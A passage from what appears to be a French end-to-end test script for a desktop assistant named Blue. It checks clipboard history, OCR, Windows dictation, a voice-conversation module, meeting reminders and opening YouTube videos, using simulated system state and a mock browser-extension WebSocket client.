        await page.waitForFunction(() => /C'est recopié/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), null, { timeout: 8000, polling: 100 }).catch(() => {});
        await attendre(500);
        const recopie = ((await reps()).pop() || ''), copie = (await etatI()).copie;
        const surDisque = fs.readdirSync(donnees).filter(n => fs.statSync(path.join(donnees, n)).isFile()).some(n => { try { return /budget est valid/.test(fs.readFileSync(path.join(donnees, n), 'utf8')); } catch (e) { return false; } });
        chk(/« Rendez-vous à la gare »[\s\S]*« Le budget est validé »/.test(liste) && !/sk-b|Tr0ub4dor/.test(liste) && /C'est recopié : « Le budget est validé »/.test(recopie) && copie === 'Le budget est validé' && !surDisque && recus.length === nI,
          '« qu\'ai-je copié récemment ? » : les textes copiés, le plus récent d\'abord, sans la clé ni le mot de passe ; « Recopier » remet le texte choisi ; rien sur le disque, rien vers l\'IA', { liste, recopie, copie, surDisque });
      }

      /* (7) le texte d'une fenêtre ou de l'écran : l'OCR de Windows (en essai, blueEtat.ocrSimule), sans carte, privé ;
         aucune capture rangée dans les dossiers */
      {
        await app.evaluate(() => { const e = global.blueEtat; e.ocrSimule = 'Facture n° 2026-118\nTotal : 1 250 euros'; e.fenetresSimulees = [{ id: 'window:11:0', nom: 'Facture - Word' }, { id: 'window:12:0', nom: 'Calculatrice' }]; });
        const captures = () => { try { return fs.readdirSync(path.join(docs, 'Captures')).length; } catch (e) { return 0; } }, c0 = captures();
        const word = await dire('Lis le texte de la fenêtre Word'), ecran = await dire('Copie le texte de l\'écran');
        const e7 = await etatI();
        await app.evaluate(() => { delete global.blueEtat.ocrSimule; delete global.blueEtat.fenetresSimulees; });
        chk(/Le texte de « Facture - Word » \(2 lignes/.test(word) && /Total : 1 250 euros/.test(word) && /Facture n° 2026-118/.test(word) && /Le texte de votre écran/.test(ecran)
          && e7.ocr.some(x => x.nom === 'Facture - Word') && e7.ocr.some(x => x.nom === '') && captures() === c0 && recus.length === nI,
          '« lis le texte de la fenêtre Word » : la fenêtre retrouvée par son titre, son texte lu sur le poste (ses nombres gardés), dans un bloc à copier ; « copie le texte de l\'écran » de même ; rien n\'est rangé, rien ne part', { word: word.slice(0, 160), ecran: ecran.slice(0, 80), ocr: e7.ocr });
      }

      /* (8) la dictée : celle de Windows (Windows + H), la première fois dite (la voix part chez Microsoft) */
      {
        const d0 = (await etatI()).dictees, nR = (await reps()).length;
        const ok1 = await page.evaluate(async () => { try { localStorage.removeItem('blue.bureau.dictee.dite'); return await window.blueBureau.dicter(); } catch (e) { return 'absent'; } });
        await attendre(1500);
        const ok2 = await page.evaluate(async () => { try { return await window.blueBureau.dicter(); } catch (e) { return 'absent'; } });
        await attendre(1200);
        const dits = (await reps()).slice(nR).filter(x => /votre voix part chez Microsoft/.test(x)), d1 = (await etatI()).dictees;
        const titreMicro = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="dicter"]'); return b ? b.getAttribute('title') || b.getAttribute('aria-label') || '' : null; });
        chk(ok1 === true && ok2 === true && d1 - d0 === 2 && dits.length === 1 && (titreMicro === null || /Microsoft/.test(titreMicro)),
          'la dictée : le micro lance celle de Windows (Windows + H) dans le champ ; la première fois, Blue dit que la voix part chez Microsoft (l\'infobulle du micro aussi)', { ok1, ok2, dictees: d1 - d0, dits: dits.length, titreMicro });
      }

      /* (10) « Rejoindre » dans la bande : un rendez-vous en ligne qui approche ; son lien est celui de l'agenda */
      {
        const p2 = n => String(n).padStart(2, '0'), local = ms => { const d = new Date(ms); return d.getFullYear() + p2(d.getMonth() + 1) + p2(d.getDate()) + 'T' + p2(d.getHours()) + p2(d.getMinutes()) + '00'; };
        const debut = (Math.floor(Date.now() / 6e4) + 9) * 6e4, ics = path.join(tmp, 'iles.ics');
        fs.writeFileSync(ics, ['BEGIN:VCALENDAR', 'VERSION:2.0', 'BEGIN:VEVENT', 'UID:iles1', 'DTSTART:' + local(debut), 'DTEND:' + local(debut + 30 * 6e4), 'SUMMARY:Point Teams des îles', 'X-MICROSOFT-SKYPETEAMSMEETINGURL:https://teams.microsoft.com/l/meetup-join/iles', 'END:VEVENT', 'END:VCALENDAR'].join('\r\n'));
        reglage({ agenda: [ics], prevenir: 0 });
        await app.evaluate(({ BrowserWindow }, d) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); w.webContents.send('rappel', { type: 'agenda', annonce: 'iles-rdv', debut: d, titre: 'Point Teams des îles', rejoindre: { titre: 'Point Teams des îles', debut: d }, texte: 'Dans 9 minutes : Point Teams des îles.' }); }, debut);
        await attendre(1200);
        const bandeR = await page.evaluate(() => { try { return window.blueBureau.bande().rdv || null; } catch (e) { return 'absent'; } });
        const n0 = (await etatI()).reunions.length, fait = await page.evaluate(() => { try { return window.blueBureau.faireBande('rdv'); } catch (e) { return 'absent'; } });
        await attendre(800);
        const rej = (await etatI()).reunions.slice(n0);
        await page.evaluate(() => window.blueBureau.sansRdv && window.blueBureau.sansRdv()); reglage();
        chk(bandeR && bandeR.texte === 'Rendez-vous' && bandeR.action === 'Rejoindre' && fait === true && rej.some(x => x.ou === 'rejoindre' && /teams\.microsoft\.com/.test(x.url)),
          'un rendez-vous en ligne qui approche : la bande a « Rejoindre », qui ouvre le lien trouvé dans l\'agenda (jamais une adresse de la page)', { bandeR, fait, rej });
      }
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(400);
    }
    console.log('═══ LA CONVERSATION À LA VOIX (03/12/2026)');
    {
      /* l'idée 7 des agents du bureau (le propriétaire : « je valide tout … go ») : un appui long sur le micro, ou son
         raccourci, ouvre une conversation ; la reconnaissance est celle de Windows, hors ligne (voix.cjs, un processus
         d'aide à lui) ; la phrase part comme une question tapée, la réponse est dite par la voix du poste, puis il réécoute.
         Dans Node seul, voix.cjs contre un faux processus d'aide (une phrase, l'arrêt, le silence, l'absence de
         reconnaissance) ; puis l'application en essai, la reconnaissance simulée (blueEtat.voix) et la voix aussi (rien
         ne sort des haut-parleurs, aucun micro ne s'ouvre) */
      const FAUX_VOIX = String.raw`
        let ecoute = false, t = [], tampon = '';
        const dire = o => process.stdout.write(JSON.stringify(o) + '\n');
        dire({ demarre: 1 });
        process.stdin.setEncoding('utf8');
        process.stdin.on('data', d => { tampon += d; let i; while ((i = tampon.indexOf('\n')) >= 0) { const l = tampon.slice(0, i); tampon = tampon.slice(i + 1); let c; try { c = JSON.parse(l); } catch (e) { continue; } traiter(c); } });
        process.stdin.on('end', () => process.exit(0));
        function traiter(c) {
          if (c.f === 'preparer') return dire(process.env.FAUX_LANGUE === 'aucune' ? { r: 1, ok: true, pret: false, langues: ['en-US'] } : { r: 1, ok: true, pret: true, langue: 'fr-FR', langues: ['en-US', 'fr-FR'] });
          if (c.f === 'ecouter') { ecoute = true; dire({ r: 1, ok: true }); JSON.parse(process.env.FAUX_SCENARIO || '[]').forEach(([ms, o]) => t.push(setTimeout(() => { if (ecoute) dire(o); }, ms))); return; }
          if (c.f === 'pause') { ecoute = false; t.forEach(clearTimeout); t = []; return dire({ r: 1, ok: true }); }
          if (c.f === 'fin') process.exit(0);
        }
        setInterval(() => {}, 1000);`;
      const vivant = pid => { if (!pid) return false; try { process.kill(pid, 0); return true; } catch (e) { return false; } };
      const jusqua = async (f, ms) => { const t0 = Date.now(); while (!f() && Date.now() - t0 < ms) await attendre(50); return !!f(); };
      try {
        const Vx = require('../bureau/voix.cjs');
        const faux = (env, op) => { const evs = []; const v = new Vx.Voix(Object.assign({ commande: [process.execPath, ['-e', FAUX_VOIX]], env: env || {}, surEvenement: e => evs.push(e) }, op || {})); return { v: v, evs: evs }; };
        /* une phrase reconnue devient une question (un bruit reconnu à 5 % est laissé ; le micro se referme après la première) ;
           ce que la personne dit se range : « merci, c'est tout » finit, seul « oui, confirme » confirme une carte */
        const a = faux({ FAUX_SCENARIO: JSON.stringify([[100, { ev: 'entendu' }], [250, { ev: 'phrase', texte: 'bruit', confiance: 0.05 }], [400, { ev: 'phrase', texte: 'quelle heure est-il', confiance: 0.82 }], [600, { ev: 'phrase', texte: 'une autre phrase', confiance: 0.9 }]]) });
        const pa = await a.v.preparer(); await a.v.ecouter(); const pidA = a.v.pid();
        await jusqua(() => a.evs.some(e => e.type === 'phrase'), 4000); await attendre(500);
        const phrases = a.evs.filter(e => e.type === 'phrase'), cl = t => Vx.comprendre(t).quoi;
        const rangees = ['Merci, c\'est tout.', 'c\'est tout', 'oui, confirme', 'Oui je confirme', 'oui', 'Confirme', 'non', 'Annule', 'Quelle heure est-il ?', 'merci'].map(cl).join();
        chk(pa.pret === true && pa.langue === 'fr-FR' && phrases.length === 1 && phrases[0].texte === 'Quelle heure est-il' && phrases[0].quoi === 'question' && a.evs.some(e => e.type === 'entendu') && a.v.ecoute === false
          && rangees === 'fin,fin,confirmer,confirmer,oui,oui,annuler,annuler,question,question',
          'voix.cjs seul : une phrase reconnue devient une question (un bruit mal reconnu est laissé, le micro se referme après la première phrase) ; « merci, c\'est tout » finit, seul « oui, confirme » confirme (« oui » ou « confirme » seuls, non), « non » annule', { pa, evs: a.evs, rangees });
        /* l'arrêt : le processus d'aide n'existe plus, la fin est dite, plus rien n'est entendu */
        await a.v.ecouter(); a.v.arreter('echap'); const vivantA = await jusqua(() => !vivant(pidA), 3000);
        const finA = a.evs.filter(e => e.type === 'fin');
        chk(!!pidA && vivantA && a.v.pid() === null && a.v.ecoute === false && finA.length === 1 && finA[0].raison === 'echap',
          'voix.cjs seul : l\'arrêt tue le processus d\'aide et dit la fin ; plus rien n\'est entendu', { pidA, finA });
        /* le silence : rien d'entendu pendant le délai (400 ms ici, 20 s pour de vrai) arrête tout ; ce qui est entendu le repousse */
        const b = faux({ FAUX_SCENARIO: JSON.stringify([[200, { ev: 'entendu' }]]) }, { silence: 400 });
        await b.v.preparer(); const t0 = Date.now(); await b.v.ecouter(); const pidB = b.v.pid();
        await jusqua(() => b.evs.some(e => e.type === 'fin'), 4000); const dt = Date.now() - t0, finB = b.evs.find(e => e.type === 'fin') || {};
        const mortB = await jusqua(() => !vivant(pidB), 3000);
        chk(Vx.SILENCE_MS === 20000 && finB.raison === 'silence' && /n'entends plus rien/.test(finB.message || '') && dt >= 550 && dt < 3000 && mortB,
          'voix.cjs seul : un silence (20 s, ici 0,4 s) arrête la conversation et le dit ; ce qu\'il entend repousse le délai ; le processus d\'aide s\'arrête', { finB, dt, mortB });
        /* l'absence : pas de français (la phrase propose la dictée de Windows), un autre système, un processus d'aide muet (borné) */
        const c = faux({ FAUX_LANGUE: 'aucune' }), rc = await c.v.preparer();
        const rs = await new Vx.Voix({ plateforme: 'linux' }).preparer();
        const m = new Vx.Voix({ commande: [process.execPath, ['-e', 'setInterval(() => {}, 1000)']], bornes: { pret: 500 } }), tm = Date.now(), rm = await m.preparer(), dm = Date.now() - tm;
        chk(rc.pret === false && rc.raison === 'langue' && /français n'est pas installée/.test(rc.message) && /dictée de Windows/.test(rc.message) && c.v.pid() === null
          && rs.pret === false && rs.raison === 'systeme' && /Windows/.test(rs.message) && rm.pret === false && rm.raison === 'aide' && dm < 3000 && m.pid() === null
          && Vx.accelDe('Ctrl+Alt+Espace') === 'CommandOrControl+Alt+Space' && Vx.accelDe('K') === null && Vx.accelDe('Maj+K') === null && Vx.lisible('CommandOrControl+Shift+F5') === 'Ctrl+Maj+F5',
          'voix.cjs seul : sans reconnaissance en français, une phrase qui propose la dictée de Windows ; ailleurs que sous Windows, dit aussi ; un processus d\'aide qui ne répond pas est arrêté à sa borne ; le raccourci tient Ctrl, Alt ou Windows', { rc, rs, rm, dm });
      } catch (e) { chk(false, 'voix.cjs seul : ' + String(e && e.message || e).slice(0, 200)); }

      /* l'application en essai : la voix du poste simulée (ce qu'il dirait est noté, sa bouche suit les mots) */
      const etatV = () => app.evaluate(() => { const v = global.blueEtat.voix || {}; return { ecoute: !!v.ecoute, commandes: (v.commandes || []).slice(), echap: !!v.echapPris, touche: v.touche || '' }; }).catch(() => ({ ecoute: false, commandes: [], echap: false, touche: '' }));
      const ecoutes = async () => (await etatV()).commandes.filter(x => x === 'ecouter').length;
      const reecoute = async n => { const t0 = Date.now(); let v; do { await attendre(150); v = await etatV(); } while (!(v.ecoute && v.commandes.filter(x => x === 'ecouter').length > n) && Date.now() - t0 < 12000); return v.ecoute && v.commandes.filter(x => x === 'ecouter').length > n; };
      const phrase = async t => { const n = await ecoutes(), ok = await app.evaluate((e, t) => !!(global.blueEtat.voix && global.blueEtat.voix.phrase(t)), t).catch(() => false); return { ok: ok, reecoute: await reecoute(n) }; };
      const dits = () => page.evaluate(() => (window.__voixDits || []).slice());
      const enConv = () => page.evaluate(() => typeof window.blue.conversation === 'function' ? window.blue.conversation() : 'absent');
      const appuiLong = () => page.evaluate(async () => { const b = document.querySelector('#blueIle [data-r="dicter"]'); if (!b) return false; const o = { bubbles: true, button: 0, pointerId: 1, isPrimary: true }; b.dispatchEvent(new PointerEvent('pointerdown', o)); await new Promise(r => setTimeout(r, 750)); b.dispatchEvent(new PointerEvent('pointerup', o)); b.dispatchEvent(new MouseEvent('click', { bubbles: true, button: 0 })); return true; });
      await page.evaluate(() => {
        const s = speechSynthesis; window.__voixAvant = { speak: s.speak, cancel: s.cancel, getVoices: s.getVoices, U: window.SpeechSynthesisUtterance }; window.__voixDits = []; window.__voixBouche = [];
        const v = { name: 'Essai', lang: 'fr-FR', localService: true, voiceURI: 'essai', default: true };
        window.SpeechSynthesisUtterance = function (t) { this.text = t; };
        s.getVoices = () => [v]; s.cancel = () => {};
        s.speak = u => { window.__voixDits.push(u.text); const e = window.blue.ile.engine; setTimeout(() => { if (u.onboundary) u.onboundary({}); window.__voixBouche.push(e.voixHaute); }, 60); setTimeout(() => { if (u.onboundary) u.onboundary({}); }, 160); setTimeout(() => { if (u.onend) u.onend({}); }, 350); };
        window.blue.etats.pinned = true; window.blue.nouvelle(); window.blue.ouvrir();
      });
      await attendre(600);
      const dictees0 = await app.evaluate(() => global.blueEtat.dictees || 0).catch(() => 0);
      /* (1) l'appui long sur le micro ouvre la conversation (pas la dictée de Windows) : il écoute, le champ le dit */
      const appui = await appuiLong();
      await reecoute(0);
      const ouverte = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="dicter"]'), q = document.getElementById('blueQ'); return { conv: typeof window.blue.conversation === 'function' ? window.blue.conversation() : 'absent', presse: b && b.getAttribute('aria-pressed'), titre: b && b.getAttribute('title'), invite: q && q.placeholder }; });
      const e1 = await etatV(), dictees1 = await app.evaluate(() => global.blueEtat.dictees || 0).catch(() => 0);
      chk(appui && ouverte.conv === true && ouverte.presse === 'true' && ouverte.invite === 'Je vous écoute…' && /Arrêter la conversation/.test(ouverte.titre || '') && e1.ecoute && e1.echap && e1.commandes.slice(0, 2).join() === 'preparer,ecouter' && dictees1 === dictees0,
        'un appui long sur le micro ouvre la conversation : la reconnaissance du poste prête puis à l\'écoute, le champ dit « Je vous écoute… », le micro pressé (un clic l\'arrête), Échap pris le temps qu\'il écoute ; ce n\'est pas la dictée de Windows', { appui, ouverte, e1, dictees: dictees1 - dictees0 });
      /* (2) une phrase part comme une question tapée ; sa réponse est dite (la bouche suit), puis il réécoute */
      const nU = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-u').length);
      const p1 = await phrase('quelle heure est-il');
      const apres1 = await page.evaluate(n => { const u = [...document.querySelectorAll('#blueIle .blue-u')].slice(n).map(x => x.textContent.trim()), r = ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''; return { u: u, r: r, invite: document.getElementById('blueQ').placeholder }; }, nU);
      const dits1 = await dits(), bouche = await page.evaluate(() => (window.__voixBouche || []).slice()), e2 = await etatV();
      chk(p1.ok && p1.reecoute && apres1.u.length === 1 && /^Quelle heure est-il/.test(apres1.u[0]) && /Il est \d{1,2} h \d\d/.test(apres1.r) && dits1.some(x => /Il est \d{1,2} h \d\d/.test(x)) && bouche.includes(true) && apres1.invite === 'Je vous écoute…' && e2.ecoute,
        'une phrase reconnue part comme une question tapée (sa bulle) ; la réponse est dite par la voix du poste, la bouche ouverte sur les mots ; puis il réécoute', { p1, apres1, dits1, bouche, e2 });
      /* (3) une carte : un « oui » seul ne la confirme pas ; « oui, confirme » oui */
      const fVoix = path.join(docs, 'voix-essai.txt');
      const p2 = await phrase('Crée un fichier voix-essai.txt avec bonjour'), carteDite = (await dits()).slice(-1)[0] || '';
      const p3 = await phrase('oui'), avantConfirme = fs.existsSync(fVoix), ditOui = (await dits()).slice(-1)[0] || '';
      const p4 = await phrase('Oui, confirme'); await attendre(300);
      const fait = (await dits()).slice(-1)[0] || '', cree = fs.existsSync(fVoix) && fs.readFileSync(fVoix, 'utf8');
      chk(p2.ok && /Je crée ce fichier/.test(carteDite) && p3.ok && !avantConfirme && /dites « oui, confirme »/.test(ditOui) && p4.ok && p4.reecoute && cree === 'bonjour\n' && /C'est fait/.test(fait),
        'une carte à la voix : un « oui » seul ne la confirme pas (il dit comment), « oui, confirme » la confirme, puis il réécoute', { p2, carteDite: carteDite.slice(0, 100), p3, avantConfirme, ditOui, p4, cree, fait: fait.slice(0, 100) });
      /* (4) « merci, c'est tout » : il répond, puis la conversation s'arrête ; la phrase ne part pas comme une question */
      const nU2 = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-u').length);
      const okMerci = await app.evaluate(() => !!(global.blueEtat.voix && global.blueEtat.voix.phrase('Merci, c\'est tout.'))).catch(() => false);
      await page.waitForFunction(() => typeof window.blue.conversation === 'function' && window.blue.conversation() === false, null, { timeout: 8000, polling: 100 }).catch(() => {});
      await attendre(300);
      const fermee = await page.evaluate(n => { const b = document.querySelector('#blueIle [data-r="dicter"]'); return { conv: typeof window.blue.conversation === 'function' ? window.blue.conversation() : 'absent', presse: b && b.getAttribute('aria-pressed'), u: document.querySelectorAll('#blueIle .blue-u').length - n, invite: document.getElementById('blueQ').placeholder }; }, nU2);
      const e3 = await etatV(), ditFin = (await dits()).slice(-1)[0] || '';
      chk(okMerci && fermee.conv === false && fermee.presse === 'false' && fermee.u === 0 && fermee.invite !== 'Je vous écoute…' && /Avec plaisir/.test(ditFin) && !e3.ecoute && !e3.echap && e3.commandes.includes('fin'),
        '« merci, c\'est tout » : il répond « Avec plaisir. », la conversation s\'arrête (le micro relâché, la reconnaissance arrêtée, Échap rendu) ; la phrase ne part pas comme une question', { okMerci, fermee, e3, ditFin });
      /* (5) le raccourci l'ouvre, Échap l'arrête ; le réglage du raccourci (la section Raccourcis) ; sans français, il le dit
         et propose la dictée de Windows */
      const nT = await ecoutes(), parTouche = await app.evaluate(() => !!(global.blueEtat.voix && global.blueEtat.voix.appuyer())).catch(() => false);
      await reecoute(nT);
      const convT = await enConv();
      const echap = await app.evaluate(() => !!(global.blueEtat.voix && global.blueEtat.voix.echapper())).catch(() => false);
      await page.waitForFunction(() => typeof window.blue.conversation === 'function' && window.blue.conversation() === false, null, { timeout: 5000, polling: 100 }).catch(() => {});
      const convE = await enConv(), e4 = await etatV();
      const reglageV = await page.evaluate(async () => {
        const r = window.blueBureau && window.blueBureau.reglageVoix; if (!r) return null;
        const essai = async a => { try { return await r.ecrire(a); } catch (e) { return { erreur: String(e && e.message || e).slice(0, 120) }; } };
        const lu = await r.lire(), aBlue = await essai('Ctrl+Alt+B'), seule = await essai('K'), j = await essai('Ctrl+Alt+J'), lu2 = await r.lire(); await essai('Ctrl+Alt+Espace');
        return { type: r.type, lu: lu, aBlue: aBlue, seule: seule, j: j, lu2: lu2 };
      }).catch(e => String(e.message).slice(0, 120));
      let gardee = null; try { gardee = (JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8')).touches || {}).voix; } catch (e) { }
      chk(parTouche && convT === true && echap && convE === false && !e4.ecoute && reglageV && reglageV.type === 'touche' && reglageV.lu === 'Ctrl+Alt+Espace' && reglageV.aBlue.ok === false && /Ouvrir Blue/.test(reglageV.aBlue.conflit || '') && /Ctrl, Alt/.test(reglageV.seule.erreur || '')
          && reglageV.j.ok === true && reglageV.lu2 === 'Ctrl+Alt+J' && gardee === 'CommandOrControl+Alt+Space',
        'son raccourci (Ctrl+Alt+Espace) ouvre la conversation, Échap l\'arrête ; le réglage « touche » du panneau le lit et le change (celui d\'Ouvrir Blue est refusé, une lettre seule aussi), gardé dans blue.json', { parTouche, convT, echap, convE, e4, reglageV, gardee });
      await app.evaluate(() => { if (global.blueEtat.voix) global.blueEtat.voix.langue = null; }).catch(() => {});
      const nR = (await reps()).length;
      /* la réponse lue une fois écrite, son geste « Dicter » posé (il vient après la phrase) : 10 s au plus */
      await appuiLong();
      await page.waitForFunction(n => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).pop(); return !!r && [...r.querySelectorAll('button')].some(b => b.dataset.href === 'dicter:') && !window.blue.ile.engine.parle; }, nR, { polling: 100, timeout: 10000 }).catch(() => {});
      const sans = await page.evaluate(n => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).pop(); return { r: r ? r.textContent : '', dicter: r ? [...r.querySelectorAll('button')].some(b => b.dataset.href === 'dicter:') : false }; }, nR);
      const convS = await enConv(), e5 = await etatV();
      await app.evaluate(() => { if (global.blueEtat.voix) global.blueEtat.voix.langue = 'fr-FR'; }).catch(() => {});
      chk(/français n'est pas installée/.test(sans.r) && /dictée de Windows/.test(sans.r) && sans.dicter && convS === false && !e5.ecoute,
        'sans reconnaissance de la voix en français, Blue le dit en une phrase et propose la dictée de Windows ; la conversation ne s\'ouvre pas', { sans, convS, e5 });
      await page.evaluate(() => { const s = speechSynthesis, a = window.__voixAvant; delete s.speak; delete s.cancel; delete s.getVoices; if (a) window.SpeechSynthesisUtterance = a.U; window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(400);
    }
    console.log('═══ JOUER SUR YOUTUBE : LA PREMIÈRE VIDÉO S\'OUVRE ET SE LANCE (03/12/2026)');
    {
      /* (03/12/2026, le propriétaire : « quand je lui demande de faire la même chose dans un navigateur, YouTube par exemple,
         pour jouer un contenu, il ne me comprend pas ou il ne parvient pas ») « joue », « lance », « mets », « regarde » sur
         YouTube : main trouve la première vidéo de la recherche (simulée : blueEtat.youtube), et c'est elle qui s'ouvre, pas la
         page de résultats ; rien de trouvé, les résultats comme avant ; « va sur YouTube cherche … » reste une recherche. */
      reglage();
      await app.evaluate(() => { const e = global.blueEtat; e.youtube = new Proxy({}, { get: (o, k) => typeof k === 'string' && !/introuvable/.test(k) ? { id: 'abcdefghijk', titre: 'Vidéo : ' + k + ' ✨ [beats to relax/study to] · une longue soirée de musique douce pour travailler' } : undefined }); e.youtubeDemandes = []; e.navigateur.systeme.length = 0; });
      const r1 = await dire('Joue des vidéos de chats sur YouTube');
      const o1 = await app.evaluate(() => global.blueEtat.navigateur.systeme.slice(-1)[0] || '');
      const r2 = await dire('lance une musique de Lumo');
      const o2 = await app.evaluate(() => global.blueEtat.navigateur.systeme.slice(-1)[0] || '');
      const r3 = await dire('Joue la vidéo introuvable sur youtube');
      const o3 = await app.evaluate(() => global.blueEtat.navigateur.systeme.slice(-1)[0] || '');
      const r4 = await dire('va sur youtube cherche GTA 6');
      const o4 = await app.evaluate(() => global.blueEtat.navigateur.systeme.slice(-1)[0] || '');
      const demandes = await app.evaluate(() => global.blueEtat.youtubeDemandes.slice());
      chk(o1 === 'https://www.youtube.com/watch?v=abcdefghijk' && /Je lance « Vidéo : .*chats.* » sur YouTube/.test(r1)
        && o2 === 'https://www.youtube.com/watch?v=abcdefghijk' && /Je lance/.test(r2)
        && /^https:\/\/www\.youtube\.com\/results\?search_query=/.test(o3) && /voici les résultats/.test(r3)
        && /^https:\/\/www\.youtube\.com\/results\?search_query=GTA/.test(o4) && demandes.length === 3,
        'jouer sur YouTube : « joue des vidéos de chats sur YouTube », « lance une musique de Lumo » ouvrent la première vidéo (elle se lance) ; rien de trouvé, les résultats ; « va sur YouTube cherche GTA 6 » reste une recherche',
        { r1: r1.slice(0, 140), o1, r2: r2.slice(0, 140), o2, r3: r3.slice(0, 160), o3, r4: r4.slice(0, 120), o4, demandes });
      /* (03/12/2026, le propriétaire : « est-ce qu'il ne fait pas de live stream pour naviguer dans YouTube ? ») le navigateur
         relié, il le fait sous ses yeux : YouTube devant, la recherche tapée dans son champ, Entrée, un clic sur la première
         vidéo, reconnue à son titre ; l'onglet déjà sur YouTube revient devant sans se recharger ; une page sans champ de
         recherche (un consentement) : la vidéo par son adresse. Une fausse extension (son origine, après « Relier ») joue
         YouTube et note chaque geste ; rien ne s'ouvre par le système. */
      {
        const NvY = require(path.join(__dirname, '..', 'bureau', 'navigateur.cjs')), cryptoY = require('crypto'), netY = require('net');
        const idY = NvY.idDeCle(JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'navigateur', 'manifest.json'), 'utf8')).key);
        const yt = { url: 'https://exemple.fr/', etape: 'autre', q: '', consentement: false, gestes: [] };
        let extY = null;
        const repondreY = m => {
          const a = m.args || {}; let r = {};
          yt.gestes.push(m.quoi + (m.quoi === 'agir' ? ':' + a.faire + ':' + a.ref + ':' + (a.valeur || a.touche || '') : m.quoi === 'aller' ? ':' + a.url + (a.memeSite ? ':memeSite' : '') + (a.reprendre ? ':reprendre' : '') : ''));
          if (m.quoi === 'onglet') r = { titre: 'Onglet', url: yt.url };
          else if (m.quoi === 'aller') { yt.url = a.url; yt.etape = /youtube\.com\/watch/.test(a.url) ? 'video' : /youtube\.com/.test(a.url) ? 'accueil' : 'autre'; r = { url: a.url }; }
          else if (m.quoi === 'voir') r = { texte: 'Page : YouTube · ' + yt.url + '\nÉléments (6) :\n' + (yt.consentement ? '[1] bouton « Tout accepter »\n[2] bouton « Tout refuser »' : '[3] lien « Accueil YouTube »\n[4] liste « Rechercher » = ""\n[5] bouton « Search »')
            + (yt.etape === 'resultats' ? '\n[21] lien « Mix »\n[26] lien « kudasai · 3:30 »\n[29] lien « 6:10:58 En cours de lecture »\n[30] lien « ' + ('Vidéo : ' + yt.q.toLowerCase() + ' ✨ [beats to relax/study to] · une longue soirée de musique douce pour travailler').slice(0, 80) + ' »\n[34] lien « Accéder à la chaîne Lofi »' : '') };
          else if (m.quoi === 'agir' && a.faire === 'remplir') { yt.q = a.valeur; r = { fait: true, valeur: a.valeur }; }
          else if (m.quoi === 'agir' && a.faire === 'touche') { yt.etape = 'resultats'; yt.url = 'https://www.youtube.com/results?search_query=' + encodeURIComponent(yt.q); r = { fait: true }; }
          else if (m.quoi === 'agir' && a.faire === 'cliquer') { if (a.ref === 30) { yt.etape = 'video'; yt.url = 'https://www.youtube.com/watch?v=abcdefghijk'; } r = { fait: true }; }
          extY.envoyer({ type: 'reponse', id: m.id, ok: true, resultat: r });
        };
        /* un client WebSocket minimal (l'origine de l'extension de Blue, des trames masquées), qui répond aux commandes */
        const clientY = origine => new Promise(ok => {
          const s = netY.connect(PORT_NAV, '127.0.0.1'), cle = cryptoY.randomBytes(16).toString('base64'), recus = []; let tampon = Buffer.alloc(0), ouvert = false;
          const envoyer = o => { const d = Buffer.from(JSON.stringify(o)), m = cryptoY.randomBytes(4), n = d.length, h = n < 126 ? Buffer.from([0x81, 0x80 | n]) : Buffer.from([0x81, 0x80 | 126, n >> 8, n & 255]); const x = Buffer.alloc(n); for (let i = 0; i < n; i++) x[i] = d[i] ^ m[i & 3]; s.write(Buffer.concat([h, m, x])); };
          s.on('data', d => {
            tampon = Buffer.concat([tampon, d]);
            if (!ouvert) { const i = tampon.indexOf('\r\n\r\n'); if (i < 0) return; ouvert = /^HTTP\/1\.1 101/.test(tampon.slice(0, i).toString()); tampon = tampon.slice(i + 4); ok({ ouvert: ouvert, envoyer: envoyer, recus: recus, fermer: () => s.destroy() }); }
            while (tampon.length >= 2) { let n = tampon[1] & 127, p = 2; if (n === 126) { n = tampon.readUInt16BE(2); p = 4; } if (tampon.length < p + n) break; const op = tampon[0] & 15, d2 = tampon.slice(p, p + n); tampon = tampon.slice(p + n); if (op === 1) { let m = null; try { m = JSON.parse(d2.toString()); } catch (e) { } if (m) { recus.push(m); if (m.type === 'commande') repondreY(m); } } }
          });
          s.on('error', () => { }); s.on('close', () => { if (!ouvert) ok({ ouvert: false, recus: recus, fermer: () => { } }); });
          s.write('GET /navigateur HTTP/1.1\r\nHost: 127.0.0.1:' + PORT_NAV + '\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: ' + cle + '\r\nSec-WebSocket-Version: 13\r\nOrigin: ' + origine + '\r\n\r\n');
        });
        const repLongue = async q => {
          const n = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
          await page.evaluate(() => { const i = window.blue.ile; if (i.mode !== 'expanded' || i.view !== 'prompt') window.blue.ouvrir(); });
          await page.fill('#blueQ', q); await page.press('#blueQ', 'Enter');
          await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /YouTube/.test(x.textContent)) && !window.blue.ile.engine.parle, n, { polling: 150, timeout: 30000 }).catch(() => {});
          return page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(x => x.textContent).join(' | '), n);
        };
        await dire('Relie mon navigateur'); await confirmer();
        extY = await clientY('chrome-extension://' + idY); if (extY.ouvert) extY.envoyer({ type: 'decouverte' });
        await page.waitForFunction(() => window.bureau.navigateur.etat().then(e => e.relie), null, { polling: 200, timeout: 8000 }).catch(() => {});
        const relieY = await page.evaluate(() => window.bureau.navigateur.etat().then(e => e.relie));
        await attendre(1200);
        const sys0 = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
        yt.gestes.length = 0; const d1 = await repLongue('Joue des vidéos de chats sur YouTube'); const g1 = yt.gestes.slice(), u1 = yt.url;
